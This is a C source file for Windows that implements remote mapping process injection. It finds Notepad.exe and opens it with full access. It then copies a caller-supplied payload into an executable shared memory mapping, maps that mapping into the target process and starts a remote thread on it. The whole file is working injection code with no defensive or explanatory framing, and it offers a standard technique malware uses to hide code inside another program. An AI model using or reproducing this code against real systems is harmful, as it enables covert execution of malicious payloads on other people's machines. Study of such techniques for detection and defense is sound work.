#include "RemoteMappingInjection.h"

HANDLE
FetchRemoteProcessHandle
(
	_In_ LPCWSTR TargetProcess
)
{

	HANDLE			SnapHandle = NULL;
	HANDLE			ProcessHandle = NULL;
	PROCESSENTRY32W pe32 = { 0 };

	pe32.dwSize = sizeof(pe32);

	if ((SnapHandle = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)) == NULL)
	{
		PRINT_ERROR("CreateToolhelp32Snapshot");
		return NULL;
	}

	if (!Process32FirstW(SnapHandle, &pe32))
	{
		PRINT_ERROR("Process32FirstW");
		CloseHandle(SnapHandle);
		return NULL;
	}

	do
	{
		if (_wcsicmp(pe32.szExeFile, TargetProcess) == 0)
		{

			if ((ProcessHandle = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pe32.th32ProcessID)) == NULL)
			{
				PRINT_ERROR("OpenProcess");
				CloseHandle(SnapHandle);
				return NULL;
			}

			CloseHandle(SnapHandle);

			return (ProcessHandle != NULL) ? ProcessHandle : NULL;

			break;
		}

	} while (Process32NextW(SnapHandle, &pe32));


	if (SnapHandle != NULL && SnapHandle != INVALID_HANDLE_VALUE)
		CloseHandle(SnapHandle);

	return NULL;

}

BOOL RemoteMappingInjection
(
	_In_ PVOID Payload,
	_In_ SIZE_T PayloadSize
)
{

	BOOL	State			= TRUE;

	HANDLE	ProcessHandle	= NULL;
	HANDLE	FileHandle		= NULL;
	HANDLE	ThreadHandle	= NULL;

	PVOID	LocalAddress	= NULL;
	PVOID	RemoteAddress	= NULL;

	if ((ProcessHandle = FetchRemoteProcessHandle(L"Notepad.exe")) == NULL)
	{
		PRINT_ERROR("FetchRemoteProcessHandle");
		return FALSE;
	}

	if (!(FileHandle = CreateFileMappingW(INVALID_HANDLE_VALUE, NULL, PAGE_EXECUTE_READWRITE, 0, PayloadSize, NULL)) || FileHandle == INVALID_HANDLE_VALUE)
	{
		WARN("Failed To Create a New File Mapping!");
		PRINT_ERROR("CreateFileMappingW");
		State = FALSE; goto _END_FUNC;
	}

	INFO("[0x%p] File Handle", FileHandle);

	if (!(LocalAddress = MapViewOfFile(FileHandle, FILE_MAP_WRITE, 0, 0, PayloadSize)) || LocalAddress == NULL)
	{
		WARN("Failed To Map Payload to File!");
		PRINT_ERROR("MapViewOfFile");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Mapped %zu Bytes to Local Address", PayloadSize);

	RtlCopyMemory(LocalAddress, Payload, PayloadSize);

	INFO("Copied Payload into Local Address");

	if (!(RemoteAddress = MapViewOfFile2(FileHandle, ProcessHandle, 0, NULL, 0, 0, PAGE_EXECUTE_READWRITE)) || RemoteAddress == NULL)
	{
		WARN("Failed To Map Payload to Remote Address!");
		PRINT_ERROR("RemoteAddress");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Created New Mapped Address into Remote Process");

	if (!(ThreadHandle = CreateRemoteThreadEx(ProcessHandle, NULL, 0, (LPTHREAD_START_ROUTINE)RemoteAddress, NULL, 0, NULL, NULL)) || ThreadHandle == NULL)
	{
		WARN("Failed To Create Thread Pointing to Our Payload!");
		PRINT_ERROR("ThreadHandle");
		State = FALSE; goto _END_FUNC;
	}

	INFO("[0x%p] Thread Handle", ThreadHandle);
	INFO("Thread Pointing to Our Payload");

	OKAY("DONE!");

_END_FUNC:

	if (ProcessHandle != NULL && ProcessHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ProcessHandle);

	if (ThreadHandle != NULL && ThreadHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ThreadHandle);

	if (LocalAddress != NULL)
		UnmapViewOfFile(LocalAddress);

	if (RemoteAddress != NULL)
		UnmapViewOfFile(RemoteAddress);

	return State;

}